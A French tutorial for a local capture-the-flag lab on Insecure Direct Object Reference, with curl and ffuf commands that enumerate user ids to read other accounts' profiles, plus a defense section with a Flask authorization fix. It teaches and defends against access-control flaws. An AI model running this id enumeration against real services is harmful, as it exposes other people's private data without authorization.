# Insecure Direct Object Reference (IDOR)

Challenge cible : **http://localhost:5006/** (Réseau Pro). Compte de test : `alice / alicepass123`.

## Résumé

L'application identifie les objets (profils, factures, commandes...) par un identifiant simple (souvent un nombre) passé dans l'URL ou l'API, et vérifie seulement que **tu es connecté**, jamais que l'objet demandé **t'appartient**. Il suffit de changer l'id pour voir — ou modifier — les données de quelqu'un d'autre.

## Sous-types

### Escalade horizontale
Tu accèdes aux données d'un AUTRE utilisateur de même niveau de privilège que toi (le profil de Bob alors que tu es connecté en Alice). C'est une violation de la frontière entre comptes, pas entre rôles.

### Escalade verticale
Tu accèdes à des données ou actions réservées à un rôle supérieur au tien (le profil admin, un endpoint `/admin/...`) en étant connecté avec un compte utilisateur normal — exactement ce que fait ce challenge en atteignant l'id 1337.

### BOLA (Broken Object Level Authorization)
Le nom que l'OWASP API Security Top 10 donne à l'IDOR côté API : la vulnérabilité n°1 des API REST/GraphQL, car chaque endpoint doit réimplémenter sa propre vérification — il suffit d'en oublier un.

### Mass assignment (cousine proche)
Pas un défaut sur l'id consulté, mais sur les champs modifiables : une API accepte tous les champs envoyés dans le corps d'une requête (`PATCH /profile`) sans liste blanche, permettant d'envoyer `"role": "admin"` ou `"balance": 99999` alors que seuls `"bio"` ou `"nom"` étaient censés être modifiables.

## 1. Se connecter et observer son propre appel

```bash
curl -s -c cookies.txt http://localhost:5006/ -d "username=alice" -d "password=alicepass123"
curl -s -b cookies.txt http://localhost:5006/api/user/2/profile
```

Alice a l'id `2`. Note que la réponse contient ses infos.

## 2. Changer l'id — IDOR

```bash
curl -s -b cookies.txt http://localhost:5006/api/user/1337/profile
curl -s -b cookies.txt http://localhost:5006/api/user/3/profile
```

Le serveur renvoie le profil demandé sans vérifier qu'il correspond à la session connectée → le profil admin (id=1337) sort, flag inclus.

## 3. Énumérer systématiquement

```bash
for i in $(seq 1 1500); do
  curl -s -b cookies.txt "http://localhost:5006/api/user/$i/profile" \
    | grep -q '"error"' || echo "id $i : accessible"
done
```

## 4. Où chercher des IDOR en général

- URLs : `/invoice?id=1042`, `/order/8831`, `/document/report-2024-03.pdf`
- API REST : `/api/users/<id>`, `/api/orders/<id>/items`
- Paramètres cachés dans des formulaires (`<input type="hidden" name="user_id" value="2">`)
- Export/téléchargement de fichiers par id séquentiel
- WebSocket / GraphQL : mêmes principes, souvent moins testés donc moins protégés

## 5. Identifiants non séquentiels (UUID) — pas une protection totale

Un UUID empêche l'énumération par force brute, mais si l'UUID d'un autre utilisateur **fuite** ailleurs (dans un email, une URL partagée, un autre endpoint qui le révèle), le même défaut de contrôle d'accès reste exploitable. L'IDOR, c'est l'absence de vérification d'autorisation, pas la prévisibilité de l'id.

## 6. Outils

```bash
# Autorize (extension Burp) : rejoue chaque requête avec une session différente
# pour détecter automatiquement les manques de contrôle d'accès.

# Avec ffuf, fuzzer une plage d'ids :
ffuf -u "http://localhost:5006/api/user/FUZZ/profile" -w <(seq 1 2000) -b "session=TON_COOKIE"
```

## 7. Codes HTTP : le signal qui manque ici

Teste les trois cas sur ce challenge et observe les codes :

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:5006/api/user/2/profile
# -> 401 : pas de cookie de session -> "je ne sais pas qui tu es"

curl -s -o /dev/null -w "%{http_code}\n" -b cookies.txt http://localhost:5006/api/user/99999/profile
# -> 404 : connecté, mais cet id n'existe pas

curl -s -o /dev/null -w "%{http_code}\n" -b cookies.txt http://localhost:5006/api/user/1337/profile
# -> 200 !! alors que ce n'est PAS ton profil
```

Le troisième cas devrait renvoyer **403** ("je sais qui tu es, et ce n'est pas le tien") — et c'est
précisément son absence qui constitue la vulnérabilité. En reconnaissance sur une vraie cible,
l'inverse est un signal fort : si tu attends un **403** sur un id qui n'est pas le tien et que tu
obtiens un **200** à la place, tu viens de trouver un IDOR. C'est littéralement le test à
automatiser avec l'extension Burp "Autorize" citée plus haut : elle rejoue chaque requête avec une
session différente et surligne tout ce qui *aurait dû* être 403 mais ne l'est pas.

## Défense

- Chaque accès à un objet doit vérifier : **cet utilisateur a-t-il le droit sur CET id précis ?** (pas juste "est-il connecté") — la correction du challenge serait :

```python
@app.route("/api/user/<int:user_id>/profile")
def api_profile(user_id):
    if session.get("user_id") != user_id and not session.get("is_admin"):
        return jsonify({"error": "accès refusé"}), 403
    ...
```

- Centraliser cette vérification (décorateur / middleware), ne jamais la refaire à la main à chaque route — c'est l'oubli d'UNE SEULE route qui crée la faille.
- Liste blanche explicite des champs modifiables dans chaque endpoint d'écriture, jamais un `**request.json` accepté tel quel (contre le mass assignment).
- Logger et alerter sur les accès refusés répétés (signe d'énumération en cours).
